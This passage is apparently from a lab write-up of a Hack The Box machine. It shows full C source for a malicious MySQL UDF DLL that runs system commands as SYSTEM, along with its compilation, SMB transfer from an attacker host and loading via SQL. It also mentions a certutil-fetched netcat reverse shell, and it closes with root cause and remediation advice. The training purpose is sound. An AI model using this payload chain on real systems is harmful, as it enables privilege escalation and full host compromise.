  bool const_item;
  void *extension;
} UDF_INIT;

#endif
```
- Building the MySQL UDF header that matches the service version we found.

```c
$ nano udf.c
#include <windows.h>
#include <stdlib.h>
#include <string.h>
#include "mysql_udf.h"

// Main function, called via SQL: SELECT sys_exec('whoami');
__declspec(dllexport)
long long sys_exec(UDF_INIT *initid, UDF_ARGS *args, char *is_null, char *error) {
    if (args->arg_count < 1 || args->args[0] == NULL) {
        *error = 1;
        return 0;
    }
    
    // Buffer overflow protection by reading the string length from MySQL
    char cmd[4096];
    unsigned long n = args->lengths[0];
    if (n >= sizeof(cmd)) n = sizeof(cmd) - 1;
    memcpy(cmd, args->args[0], n);
    cmd[n] = '\0';
    
    // Runs the Windows command. Since mysqld runs as SYSTEM,
    // this cmd.exe call runs as SYSTEM too!
    return (long long) system(cmd);
}

// Init function (called once on CREATE FUNCTION)
__declspec(dllexport)
bool sys_exec_init(UDF_INIT *initid, UDF_ARGS *args, char *message) {
    if (args->arg_count != 1 || args->arg_type[0] != STRING_RESULT) {
        strcpy(message, "sys_exec requires exactly 1 STRING argument");
        return true; // Return true = Error
    }
    initid->maybe_null = false;
    return false; // Return false = Success
}

// Cleanup function
__declspec(dllexport)
void sys_exec_deinit(UDF_INIT *initid) {}
```
- Writing the payload for the UDF exploit.

```bash
$ x86_64-w64-mingw32-gcc -shared -O2 -o udf.dll udf.c
```
- Compiling it into a weapon — a 64-bit DLL.

```bash
$ file udf.dll
```
- Validating the compiled file to make sure it matches the target.

> SMUGGLING (FILE TRANSFER)
```bash
$ sudo impacket-smbserver -smb2support -username touch -password 'TouchShare!42' loot .
```
- Spinning up an SMB server to transfer the DLL — preserves binary integrity, avoids AV heuristics tripping on an HTTP download, and keeps artifact cleanup simple.

> Exploitation
```sql
C:\Temp>C:\MySQL\bin\mysql.exe -u root -p<redacted>
C:\MySQL\bin\mysql.exe -u root -p<redacted>
mysql: [Warning] Using a password on the command line interface can be insecure.
CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'udf.dll';
SELECT sys_exec('whoami > C:\\Temp\\proof.txt');
exit;
sys_exec('whoami > C:\\Temp\\proof.txt')
0
ERROR 1064 (42000) at line 3: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near 'exit' at line 1
```
- Ignore that syntax error — we can prove it worked by reading back `proof.txt`.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
[GATE 1] Service Context 
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: MySQL80
        TYPE               : 10  WIN32_OWN_PROCESS 
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\MySQL\bin\mysqld.exe --defaults-file=C:\MySQL\my.ini MySQL80
        LOAD_ORDER_GROUP   : 
        TAG                : 0
        DISPLAY_NAME       : MySQL 8.0
        DEPENDENCIES       : 
        SERVICE_START_NAME : LocalSystem
 
[GATE 2] MySQL Architecture 
mysql: [Warning] Using a password on the command line interface can be insecure.
@@version       @@version_compile_machine       @@plugin_dir
8.0.42  x86_64  C:\\MySQL\\lib\\plugin\\
 
[GATE 3] ACL Plugin Dir 
C:\MySQL\lib\plugin BUILTIN\Administrators:(I)(OI)(CI)(F)
                    NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                    BUILTIN\Users:(I)(OI)(CI)(RX)
                    NT AUTHORITY\Authenticated Users:(I)(M)
                    NT AUTHORITY\Authenticated Users:(I)(OI)(CI)(IO)(M)

Successfully processed 1 files; Failed processing 0 files
```
- **GATE 1 proof** — `SERVICE_START_NAME: LocalSystem`. The MySQL service on this box runs as `LocalSystem` (`NT AUTHORITY\SYSTEM`), the "god-mode" account with unrestricted access to the whole system.
- **GATE 2 proof** — `8.0.42 x86_64 C:\MySQL\lib\plugin\`. `x86_64` confirms a 64-bit architecture, which matters: our DLL has to be compiled as 64-bit, or MySQL will flat-out refuse to load it. `C:\MySQL\lib\plugin\` is MySQL's "sacred room" — for security reasons, it will only load DLLs from this exact plugin directory.
- **GATE 3 proof** — `NT AUTHORITY\Authenticated Users:(I)(M)`. This is the key to the whole attack: the `(M)` flag means Modify rights — the ability to write, change, and drop files. `KioskUser` belongs to the `Authenticated Users` group, so even though the plugin folder technically belongs to MySQL/SYSTEM, a Windows ACL misconfiguration lets a regular authenticated user smuggle files straight into it.

```bash
udf.dll: PE32+ executable for MS Windows 5.02 (DLL), x86-64, 19 sections
```
- File matches the target's architecture spec.

```bash
C:\Temp>net use \\<ATTACKER-IP>\loot /user:touch TouchShare!42
net use \\<ATTACKER-IP>\loot /user:touch TouchShare!42
The command completed successfully.

C:\Temp>copy \\<ATTACKER-IP>\loot\udf.dll C:\MySQL\lib\plugin\
copy \\<ATTACKER-IP>\loot\udf.dll C:\MySQL\lib\plugin\
        1 file(s) copied.

C:\Temp>dir C:\MySQL\lib\plugin\udf.dll
dir C:\MySQL\lib\plugin\udf.dll
 Volume in drive C has no label.
 Volume Serial Number is 9B34-EFD9

 Directory of C:\MySQL\lib\plugin

11/30/2026  03:53 AM            88,798 udf.dll
               1 File(s)         88,798 bytes
               0 Dir(s)   8,627,904,512 bytes free
```
- File smuggled in successfully — it's on target and ready for the exploitation stage!

```bash
C:\Temp>type C:\Temp\proof.txt
type C:\Temp\proof.txt
nt authority\system
```
- Proof confirmed — we've got the highest level of access Windows has to offer.

> Kill the shot
```bash
C:\Temp>C:\MySQL\bin\mysql.exe -u root -p<redacted> -e "SELECT sys_exec('type C:\\Users\\Administrator\\Desktop\\root.txt > C:\\Temp\\root.txt');"
C:\MySQL\bin\mysql.exe -u root -p<redacted> -e "SELECT sys_exec('type C:\\Users\\Administrator\\Desktop\\root.txt > C:\\Temp\\root.txt');"
mysql: [Warning] Using a password on the command line interface can be insecure.
sys_exec('type C:\\Users\\Administrator\\Desktop\\root.txt > C:\\Temp\\root.txt')
0

C:\Temp>type C:\Temp\root.txt
type C:\Temp\root.txt
<redacted>
```
- PWNED!!! 🎉

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**

With root credentials for MySQL in hand, UDF exploitation is the obvious path: by loading our own DLL as a user-defined function, our code inherits the privileges of the parent `mysqld` process — which runs as `NT AUTHORITY\SYSTEM`. Executing `sys_exec()` hands us the highest level of access Windows has to offer, and from there, grabbing the `root.txt` flag is trivial.

### Exploit / Solver Script (full chain summary)

```text
Short chain from start to finish (see the full script per step above):
1. Enumerate the target and discover the Nexion DeviceHub web app on :8443.
2. Brute the API with ffuf/feroxbuster to find /api/status, leaking the device serial number used as the dashboard's default password.
3. Log into the dashboard with the leaked serial and pull the KioskUser credential from the connected devices panel.
4. RDP in as KioskUser, power off both devices, trigger the booking-lookup error, and break out of the kiosk app into cmd.exe via CTRL+O.
5. Push nc.exe over HTTP (grabbed with certutil) and catch a stable reverse shell.
6. Recover the plaintext MySQL root password from ProgramData\HTB Airways\refresh-dates.bat, upload a malicious UDF DLL over SMB, and run sys_exec() to read root.txt as NT AUTHORITY\SYSTEM.
```

## 5. Failed Attempts & Lessons Learned

| Attempt | Why it failed | Lesson |
|---|---|---|
| Logging into the `:8443` web portal directly with the initial access info (`Jenny Crawford` / `KS7X2M`) | That info belongs to the kiosk's booking lookup flow, not the DeviceHub login form — wrong credential for the wrong prompt | Not every piece of recon data applies to every login screen; match the credential to the flow it was actually meant for |
| `type "ProgramData\HTB Airways\db-config.ini"` and `db-sync-replica.ps1` | `Access is denied` — ACLs lock down both files | Check every file in a directory, not just the first one that looks interesting; a locked file can sit right next to a readable one with the same secret |
| `type ProgramData\HTB Airways\db-config.ini` | Incorrectly naming directories with spaces in Windows | Windows interprets spaces in the command line as a signal to start a new command, using double quotes is the solution for specifying a directory name that contains spaces. |

## 6. Root Cause

Touch is less a single vulnerability and more a chain of small misconfigurations that compound into a full `SYSTEM` compromise:

1. **Predictable default credentials.** The Nexion DeviceHub login's "forgot password" hint openly states that the default password is the device serial number — and that serial number is itself exposed through an unauthenticated API.
2. **Unauthenticated information disclosure.** `/api/status` returns device metadata, including the serial number, with no authentication check, even though the related `/api` root path is gated.
3. **A kiosk application that doesn't fail safely.** The booking-lookup error path leaks a clickable URL/escape route instead of handling the failure internally and keeping the user locked inside the intended UI.
4. **Plaintext secrets in operational scripts.** `refresh-dates.bat` hardcodes the MySQL `root` password directly on the command line, where it's both visible in the file and recoverable from process/command history.
5. **Overly permissive NTFS ACLs.** `NT AUTHORITY\Authenticated Users` has Modify rights on `C:\MySQL\lib\plugin`, the one directory that should be locked down to Administrators/SYSTEM only — which is exactly what makes the UDF exploit possible.

**Real-world parallel:** this is a textbook version of patterns documented repeatedly in public pentest and HackTricks write-ups — IoT/kiosk dashboards shipped with serial-number-as-password defaults, and legacy MySQL deployments where the plugin directory inherits broad write permissions from a default Windows ACL instead of being explicitly hardened.

## 7. How to Prevent It (Defense Perspective)

### Remediation Recommendations

| Priority | Fix | Type | Effort |
|---|---|---|---|
| [CRITICAL] Immediate | Stop using the device serial number as a default password; force a password change on first login | Fix | Low |
| [CRITICAL] Immediate | Require authentication on every `/api/*` route, including `/api/status` — not just `/api` itself | Fix | Low |
| [HIGH] Short-term | Harden the kiosk app: catch exceptions internally, strip raw error messages/URLs from the user-facing UI | Hardening | Medium |
| [HIGH] Short-term | Remove plaintext credentials from `.bat`/`.ps1` automation scripts; pull secrets from a credential store at runtime | Fix | Medium |
| [MEDIUM] Long-term | Restrict NTFS permissions on `C:\MySQL\lib\plugin` to Administrators/SYSTEM only; remove the `Authenticated Users` Modify grant | Hardening | Low |
| [MEDIUM] Long-term | Run the MySQL service under a dedicated low-privilege service account instead of `LocalSystem`, and review UDF-related privileges (`FILE`, `INSERT`) on the `root` account | Architecture | Medium |

**Secure script example (secret storage mitigation):**

```powershell
# Before (vulnerable) — refresh-dates.bat
@echo off
C:\MySQL\bin\mysql.exe -u root -p<plaintext_password> < "C:\ProgramData\HTB Airways\refresh-dates.sql"
```

```powershell
# After (safer) — pull the secret from a vault/credential store, never hardcode it
@echo off
for /f "delims=" %%P in ('powershell -NoProfile -Command "(Get-Secret -Name MySQLRootPassword).GetNetworkCredential().Password"') do set DB_PASS=%%P
C:\MySQL\bin\mysql.exe -u root -p%DB_PASS% < "C:\ProgramData\HTB Airways\refresh-dates.sql"
```

**ACL hardening for the plugin directory:**

```powershell
icacls "C:\MySQL\lib\plugin" /remove "NT AUTHORITY\Authenticated Users"
icacls "C:\MySQL\lib\plugin" /inheritance:r /grant "BUILTIN\Administrators:(OI)(CI)F" "NT AUTHORITY\SYSTEM:(OI)(CI)F"
```

## 8. Key Takeaways

- ✅ Credentials from a previous machine aren't always reusable as-is — match them to the right form/flow before assuming they're useless.
- ✅ "Just a status check" API endpoints are prime real estate for information disclosure; authenticate every route, not just the obvious ones.
- ✅ Kiosk/locked-down apps often break on unhandled exceptions — an error pop-up with a clickable URL is a classic breakout vector.
- ✅ `certutil -urlcache -split -f` remains a go-to living-off-the-land download trick on Windows when you need to avoid bringing extra tools onto a target.
- ✅ Plaintext secrets in automation scripts (`.bat`/`.ps1`) are still one of the most common privesc sources on Windows boxes.
- ✅ MySQL UDF exploitation is very much alive wherever root/high-priv DB creds meet a writable plugin directory.

## 9. Short Timeline

| Time (relative) | Activity |
|---|---|
| 00:00 | Nmap scan reveals four open ports, including a custom web app on `8443` |
| 00:10 | Directory + API enumeration finds `/api/status`, leaking the device serial number |
| 00:20 | Serial number used to log into the DeviceHub dashboard, leaking `KioskUser` credentials |
| 00:30 | RDP in as `KioskUser`, landing on the kiosk scanner app |
| 00:40 | Kiosk breakout via the booking-lookup error pop-up → `cmd.exe` access |
| 00:50 | `nc.exe` staged and pulled via `certutil`; stable reverse shell established |
| 00:55 | `user.txt` captured |
| 01:05 | `ProgramData` enumeration surfaces a plaintext MySQL root password |
| 01:20 | UDF DLL built, validated, and smuggled in over SMB |
| 01:30 | `sys_exec()` confirms SYSTEM-level command execution |
| 01:35 | `root.txt` captured — box owned |

## References

1. HackTricks. *MySQL Privilege Escalation via UDF (User Defined Functions)*. https://book.hacktricks.xyz — accessed 2026-11-30
2. MITRE. *CWE-798: Use of Hard-coded Credentials*. https://cwe.mitre.org/data/definitions/798.html — accessed 2026-11-30
3. MITRE. *CWE-522: Insufficiently Protected Credentials*. https://cwe.mitre.org/data/definitions/522.html — accessed 2026-11-30
4. MITRE ATT&CK. *T1552.001 — Unsecured Credentials: Credentials In Files*. https://attack.mitre.org/techniques/T1552/001/
5. MITRE ATT&CK. *T1078 — Valid Accounts*. https://attack.mitre.org/techniques/T1078/
6. Microsoft Learn. *CREATE FUNCTION (UDF) — MySQL 8.0 Reference Manual*. https://dev.mysql.com/doc/refman/8.0/en/create-function-udf.html
7. A big shout-out to the HTB Community for being so helpful when we were backed into a corner and at a loss.
